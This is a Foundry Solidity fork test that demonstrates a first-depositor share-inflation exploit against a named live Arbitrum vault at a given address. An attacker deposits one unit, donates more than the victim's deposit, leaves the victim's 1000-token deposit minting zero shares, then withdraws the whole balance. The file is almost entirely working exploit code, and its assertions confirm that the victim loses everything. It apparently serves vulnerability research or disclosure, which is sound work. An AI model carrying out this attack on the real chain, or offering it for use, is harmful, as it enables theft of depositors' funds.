// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import { Test, console } from "forge-std/Test.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

interface IVault {
    function deposit(uint256 amount) external returns (uint256);
    function withdraw(uint256 shares) external returns (uint256);
    function totalSupply() external view returns (uint256);
    function underlying() external view returns (address);
    function balanceOf(address) external view returns (uint256);
    function underlyingBalanceWithInvestment() external view returns (uint256);
}

/// @notice Live Arbitrum zero-supply vault using the 0.6.12 implementation.
/// Vault: camelotV3_USDC_USDT 0x6476... (impl 0xea73..., 0.6.12).
contract LiveArbVaultForkTest is Test {
    string internal constant RPC = "https://arb1.arbitrum.io/rpc";
    address internal constant VAULT = 0x64769B9469A3F859320aD1811f08AbF6ACA5E991;
    address internal constant UNDERLYING = 0xf662d78C79F6a3a6Fa70160fcE1085A9218D114e;

    IVault internal vault;
    address internal attacker = address(0xA11CE);
    address internal victim = address(0xB0B);

    function setUp() public {
        vm.createSelectFork(RPC);
        vault = IVault(VAULT);
    }

    function test_liveArbVaultFirstDepositor() public {
        console.log("chainid:", block.chainid);
        console.log("fork block:", block.number);
        console.log("totalSupply:", vault.totalSupply());
        assertEq(vault.totalSupply(), 0, "not unseeded");
        assertEq(vault.underlying(), UNDERLYING, "unexpected underlying");
        assertEq(vault.underlyingBalanceWithInvestment(), 0, "not empty");

        uint256 v = 1000 ether;
        uint256 donation = v + 1;

        deal(UNDERLYING, attacker, 1 + donation);
        deal(UNDERLYING, victim, v);

        vm.startPrank(attacker, attacker);
        IERC20(UNDERLYING).approve(VAULT, type(uint256).max);
        (bool d1,) = VAULT.call(abi.encodeWithSignature("deposit(uint256)", uint256(1)));
        require(d1, "first deposit failed");
        IERC20(UNDERLYING).transfer(VAULT, donation);
        vm.stopPrank();

        assertEq(vault.totalSupply(), 1, "attacker should hold 1 share");

        vm.startPrank(victim, victim);
        IERC20(UNDERLYING).approve(VAULT, v);
        (bool dv,) = VAULT.call(abi.encodeWithSignature("deposit(uint256)", v));
        require(dv, "victim deposit failed");
        vm.stopPrank();

        assertEq(vault.balanceOf(victim), 0, "victim minted shares");

        uint256 before = IERC20(UNDERLYING).balanceOf(attacker);
        vm.startPrank(attacker, attacker);
        (bool wOk,) = VAULT.call(abi.encodeWithSignature("withdraw(uint256)", uint256(1)));
        vm.stopPrank();
        require(wOk, "withdraw failed");
        uint256 out = IERC20(UNDERLYING).balanceOf(attacker) - before;

        assertEq(out, 2 * v + 2, "attacker redeemed everything");
        assertEq(IERC20(UNDERLYING).balanceOf(attacker) - before, out, "profit");
        assertEq(IERC20(UNDERLYING).balanceOf(victim), 0, "victim lost deposit");
        console.log("attacker initial:", 1 + donation);
        console.log("attacker final:  ", out);
    }
}
